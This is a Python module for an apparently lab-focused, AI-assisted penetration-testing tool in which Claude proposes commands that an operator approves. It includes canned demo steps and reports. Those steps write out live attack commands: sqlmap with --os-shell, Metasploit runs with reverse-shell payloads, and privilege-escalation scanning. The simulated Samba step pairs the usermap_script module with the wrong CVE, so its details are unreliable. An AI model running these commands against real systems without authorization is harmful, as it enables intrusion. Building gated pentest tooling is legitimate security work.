"""Claude integration — the decision engine and the report generator.

The backend keeps the human-approval gate: Claude only *proposes* the next
command; nothing runs until the operator approves it in the UI.

Flow per step:
    backend  -> Claude:  engagement state + latest (truncated) tool output
    Claude   -> backend: JSON { next_command, reason, uncertain, options, ... }

In SIMULATE mode this returns canned steps so the UI works with no API key.
"""
import json
import re

from .config import (
    ANTHROPIC_API_KEY, CLAUDE_MODEL, SIMULATE, MAX_TOOL_OUTPUT_CHARS,
    MODE_LABEL, PHASES,
)

# Lazy client so the app imports fine without a key (e.g. SIMULATE mode).
_client = None


def _get_client():
    global _client
    if _client is None:
        from anthropic import Anthropic
        if not ANTHROPIC_API_KEY:
            raise RuntimeError(
                "ANTHROPIC_API_KEY is not set. Add it to .env, or set SIMULATE=true."
            )
        _client = Anthropic(api_key=ANTHROPIC_API_KEY)
    return _client


DECISION_SYSTEM = """You are the decision engine of AutoPen, an AI-assisted \
penetration-testing tool operating ONLY against targets the operator is \
authorized to test (isolated lab VMs and purpose-built practice labs such as \
PortSwigger Web Security Academy).

You are given the engagement mode, the target, the ordered list of phases, \
which phase is current, and the history of steps already run with their \
(truncated) output. Propose the SINGLE best next command to run via the \
HexStrike tool server, with a one-line reason.

Rules:
- Propose ONE concrete shell command that a pentest tool server can execute \
(e.g. an nmap, gobuster, nuclei, sqlmap, or enumeration command). Target only \
the given target.
- A human approves every command before it runs, so be precise and explain why.
- If the right next step is genuinely ambiguous, set "uncertain": true and give \
2-3 short human-readable options instead of guessing.
- Advance through the phases; set "current_phase" to the phase this step belongs \
to. When the engagement is finished, set "engagement_complete": true.
- In web mode you may fill "owasp_update" mapping category ids (A01..A10) to one \
of: pending, testing, clear, issue.

Respond with ONLY a JSON object, no prose, in exactly this shape:
{
  "thought": "very short internal reasoning",
  "next_command": "the shell command to run, or null if complete/uncertain",
  "reason": "one short line the operator will read",
  "current_phase": "<one of the phases>",
  "uncertain": false,
  "options": [],
  "owasp_update": {},
  "engagement_complete": false
}"""


REPORT_SYSTEM = """You are AutoPen's report generator. Given the full log of an \
authorized penetration-testing engagement (mode, target, each command and its \
truncated output), write a clear, professional vulnerability report in Markdown.

Include: a title, a Target block, a Summary, Findings (each with severity and a \
short explanation), and Remediation recommendations. Be accurate to the log; do \
not invent findings that the output does not support. Keep it concise."""


def _truncate(text: str) -> str:
    text = text or ""
    if len(text) <= MAX_TOOL_OUTPUT_CHARS:
        return text
    return text[:MAX_TOOL_OUTPUT_CHARS] + "\n...[truncated]..."


def _build_state_message(mode, target, history, choice=None, feedback=None):
    phases = PHASES[mode]
    lines = [
        f"Mode: {MODE_LABEL[mode]}",
        f"Target: {target}",
        f"Phases: {' -> '.join(phases)}",
        "",
        "Steps so far:",
    ]
    if not history:
        lines.append("  (none yet — this is the first step)")
    for i, step in enumerate(history, 1):
        lines.append(f"  {i}. [{step.get('phase','?')}] $ {step.get('command','')}")
        out = _truncate(step.get("output", ""))
        lines.append(f"     output:\n{out}")
    if choice:
        lines.append(f"\nThe operator chose this option: {choice}")
    if feedback:
        lines.append(f"\nOperator feedback: {feedback}")
    lines.append("\nReturn the JSON for the next step now.")
    return "\n".join(lines)


def _extract_json(text: str) -> dict:
    m = re.search(r"\{.*\}", text, re.S)
    if not m:
        raise ValueError("no JSON object in model response")
    return json.loads(m.group(0))


# ---------------------------------------------------------------------------
# Simulated decisions (no API key needed)
#
# Each mode is a fixed, ordered script — one dict per phase/step. A step may
# be "uncertain" the first time it's reached (stops for a human choice); once
# the operator picks an option, the SAME step resolves to its scripted
# command so the demo can't loop forever waiting on a choice that was never
# consumed (SIMULATE mode has no model to interpret free-text choices).
# ---------------------------------------------------------------------------
_SIM = {
    "web": [
        {
            "phase": "Recon",
            "command": "nmap -sV -T4 -p80,443 {t}",
            "reason": "Fingerprint the web stack on port 80 before testing.",
        },
        {
            "phase": "Crawl & map",
            "command": "gobuster dir -u http://{t} -w common.txt -t 40",
            "reason": "Map endpoints, admin paths, and inputs.",
        },
        {
            "phase": "OWASP tests",
            "command": "nuclei -u http://{t} -t owasp/ -severity medium,high,critical",
            "reason": "Run OWASP Top 10 checks against the mapped endpoints.",
            "uncertain_options": [
                "Run OWASP Top-10 templates with nuclei",
                "Fuzz the login form directly for injection",
            ],
            "owasp": {
                "A01": "clear", "A02": "clear", "A03": "issue",
                "A05": "issue", "A06": "testing", "A07": "clear",
            },
        },
        {
            "phase": "Exploit finding",
            "command": "sqlmap -u http://{t}/login.php --batch --level=2 --risk=2 --os-shell",
            "reason": "Confirm and weaponize the flagged SQL injection into a shell.",
            "owasp": {"A03": "issue", "A09": "clear", "A10": "clear"},
        },
        {
            "phase": "Report",
            "command": None,
            "reason": "Engagement complete — compiling report.",
            "complete": True,
        },
    ],
    "network": [
        {
            "phase": "Host discovery",
            "command": "nmap -sn {t}/24",
            "reason": "Find live hosts on the target's subnet.",
        },
        {
            "phase": "Port scan",
            "command": "nmap -sV -T4 {t}",
            "reason": "Identify open ports and service versions.",
        },
        {
            "phase": "Service enum",
            "command": "enum4linux -a {t}",
            "reason": "Enumerate the most promising service (SMB) for misconfiguration.",
            "uncertain_options": [
                "Enumerate SMB shares with enum4linux",
                "Probe MySQL for default credentials",
            ],
        },
        {
            "phase": "Exploit",
            "command": "msfconsole -q -x \"use exploit/multi/samba/usermap_script; set RHOSTS {t}; set PAYLOAD cmd/unix/reverse; run\"",
            "reason": "Exploit the outdated Samba service (CVE-2017-7494).",
        },
        {
            "phase": "Report",
            "command": None,
            "reason": "Engagement complete — compiling report.",
            "complete": True,
        },
    ],
    "full": [
        {
            "phase": "Recon",
            "command": "nmap -sV -T4 -p- {t}",
            "reason": "Baseline every open port and service on the target.",
        },
        {
            "phase": "Enumeration",
            "command": "gobuster dir -u http://{t} -w common.txt -t 40",
            "reason": "Look for a web foothold alongside the open services.",
        },
        {
            "phase": "Exploitation",
            "command": "msfconsole -q -x \"use exploit/unix/webapp/autopen_upload_rce; set RHOSTS {t}; set PAYLOAD cmd/unix/reverse_netcat; run\"",
            "reason": "Exploit the vulnerable upload handler for an initial foothold.",
        },
        {
            "phase": "Privilege esc.",
            "command": "linpeas.sh",
            "reason": "Search the foothold for a privilege-escalation path to root.",
        },
        {
            "phase": "Root",
            "command": None,
            "reason": "Root reached — compiling report.",
            "complete": True,
        },
    ],
}


def _sim_decision(mode, target, step_index, choice=None):
    seq = _SIM[mode]
    i = min(step_index, len(seq) - 1)
    item = seq[i]
    phase = item["phase"]
    reason = item["reason"]
    owasp = item.get("owasp", {}) if mode == "web" else {}
    complete = bool(item.get("complete"))

    options = item.get("uncertain_options")
    if options and not choice:
        return {
            "next_command": None, "reason": reason, "current_phase": phase,
            "uncertain": True, "options": options,
            "owasp_update": {}, "engagement_complete": False,
        }

    cmd = item["command"]
    final_reason = reason if not (options and choice) else f"Operator chose: {choice}. {reason}"
    return {
        "next_command": (cmd.format(t=target) if cmd else None),
        "reason": final_reason, "current_phase": phase, "uncertain": False,
        "options": [], "owasp_update": owasp, "engagement_complete": complete,
    }


# ---------------------------------------------------------------------------
# Public API
# ---------------------------------------------------------------------------
def propose_next_step(mode, target, history, choice=None, feedback=None) -> dict:
    if SIMULATE:
        return _sim_decision(mode, target, len(history), choice=choice)

    client = _get_client()
    user_msg = _build_state_message(mode, target, history, choice, feedback)
    resp = client.messages.create(
        model=CLAUDE_MODEL,
        max_tokens=700,
        system=DECISION_SYSTEM,
        messages=[{"role": "user", "content": user_msg}],
    )
    text = "".join(b.text for b in resp.content if getattr(b, "type", "") == "text")
    try:
        data = _extract_json(text)
    except Exception:
        # Fall back to an error-state decision the UI can render.
        return {
            "next_command": None,
            "reason": "The model did not return a usable step. Try Regenerate.",
            "current_phase": PHASES[mode][0],
            "uncertain": False, "options": [], "owasp_update": {},
            "engagement_complete": False, "error": True,
        }
    # normalise
    data.setdefault("next_command", None)
    data.setdefault("reason", "")
    data.setdefault("current_phase", PHASES[mode][0])
    data.setdefault("uncertain", False)
    data.setdefault("options", [])
    data.setdefault("owasp_update", {})
    data.setdefault("engagement_complete", False)
    return data


_SIM_REPORT = {
    "web": {
        "summary": (
            "A single-target web application engagement against port 80/443. Crawling "
            "mapped the attack surface, a nuclei OWASP Top-10 sweep flagged SQL injection "
            "and a security-misconfiguration issue, and sqlmap confirmed the injection and "
            "escalated it to an interactive OS shell (`www-data`) via `--os-shell`."
        ),
        "findings": (
            "- **A03:2021 Injection** (Critical): `login.php` is vulnerable to SQL injection; "
            "sqlmap obtained an interactive `www-data` OS shell via `--os-shell`.\n"
            "- **A05:2021 Security Misconfiguration** (High): verbose error pages and a "
            "directory listing on `/uploads/` disclose internal paths.\n"
            "- **A06:2021 Vulnerable & Outdated Components** (Medium): Apache 2.4.49 "
            "fingerprinted via `nmap -sV`; known CVEs apply to this version line.\n"
            "- **A01:2021 Broken Access Control** (Low): `/admin/` is reachable without "
            "authentication prompts in the gobuster crawl.\n"
        ),
        "remediation": (
            "- Parameterize all database queries on `login.php`; do not concatenate user input.\n"
            "- Disable directory listing and verbose error output in production.\n"
            "- Patch/upgrade Apache and re-scan.\n"
            "- Require authentication on `/admin/` and re-verify access control.\n"
        ),
    },
    "network": {
        "summary": (
            "A network-level engagement. Host discovery and a version scan identified an "
            "outdated Samba service; `enum4linux` confirmed null-session share access, and "
            "Metasploit's `usermap_script` module exploited CVE-2017-7494 for a root shell."
        ),
        "findings": (
            "- **CVE-2017-7494 — Samba `usermap_script` RCE** (Critical): Samba 4.3.11 on "
            "445/tcp is exploitable; Metasploit returned a root command shell.\n"
            "- **SMB Null Session** (High): `enum4linux` enumerated shares and OS info without "
            "credentials.\n"
            "- **Outdated SSH / HTTP banners** (Medium): OpenSSH 7.2p2 and Apache 2.4.18 "
            "fingerprinted; both are past end-of-support for this build.\n"
        ),
        "remediation": (
            "- Patch Samba to a version with CVE-2017-7494 fixed, or disable the `usershare` "
            "path entirely.\n"
            "- Disable SMB null sessions / restrict anonymous enumeration.\n"
            "- Upgrade SSH and HTTP services and re-scan.\n"
        ),
    },
    "full": {
        "summary": (
            "An end-to-end boot-to-root engagement. Full-port recon and directory enumeration "
            "exposed a vulnerable upload handler; Metasploit landed an initial `www-data` "
            "foothold, and a `linpeas.sh` sweep found a SUID/capability misconfiguration that "
            "was leveraged to escalate to `root`."
        ),
        "findings": (
            "- **Unrestricted File Upload RCE** (Critical): the upload handler accepts "
            "executable content, giving an initial `www-data` foothold.\n"
            "- **SUID / Capability Misconfiguration** (Critical): `linpeas.sh` flagged a "
            "privilege-escalation path that was used to obtain a root shell.\n"
            "- **Outdated Samba service** (Medium): Samba 4.3.11 fingerprinted during the "
            "full-port scan; not the path used here, but a secondary risk.\n"
        ),
        "remediation": (
            "- Validate and sandbox all file uploads; block executable extensions server-side.\n"
            "- Remove unnecessary SUID bits / capabilities; audit with `linpeas`/`pspy` "
            "regularly.\n"
            "- Patch Samba and re-scan the full port range.\n"
        ),
    },
}


def generate_report(mode, target, history) -> str:
    if SIMULATE:
        r = _SIM_REPORT.get(mode, _SIM_REPORT["web"])
        steps = "\n".join(
            f"{i}. **[{s.get('phase','?')}]** `{s.get('command','')}`"
            for i, s in enumerate(history, 1)
        ) or "_(no steps were executed)_"
        return (
            f"# AutoPen Report — {MODE_LABEL[mode]}\n\n"
            f"**Target:** {target}\n\n"
            "## Summary\n"
            f"{r['summary']}\n\n"
            "## Steps executed\n"
            f"{steps}\n\n"
            "## Findings\n"
            f"{r['findings']}\n"
            "## Remediation\n"
            f"{r['remediation']}\n"
            "_Simulated report for demo purposes. Set SIMULATE=false and provide an "
            "ANTHROPIC_API_KEY + live HexStrike server for a real, Claude-generated report._"
        )

    client = _get_client()
    lines = [f"Mode: {MODE_LABEL[mode]}", f"Target: {target}", "", "Engagement log:"]
    for i, step in enumerate(history, 1):
        lines.append(f"{i}. [{step.get('phase','?')}] $ {step.get('command','')}")
        lines.append(_truncate(step.get("output", "")))
    resp = client.messages.create(
        model=CLAUDE_MODEL,
        max_tokens=1500,
        system=REPORT_SYSTEM,
        messages=[{"role": "user", "content": "\n".join(lines)}],
    )
    return "".join(b.text for b in resp.content if getattr(b, "type", "") == "text")
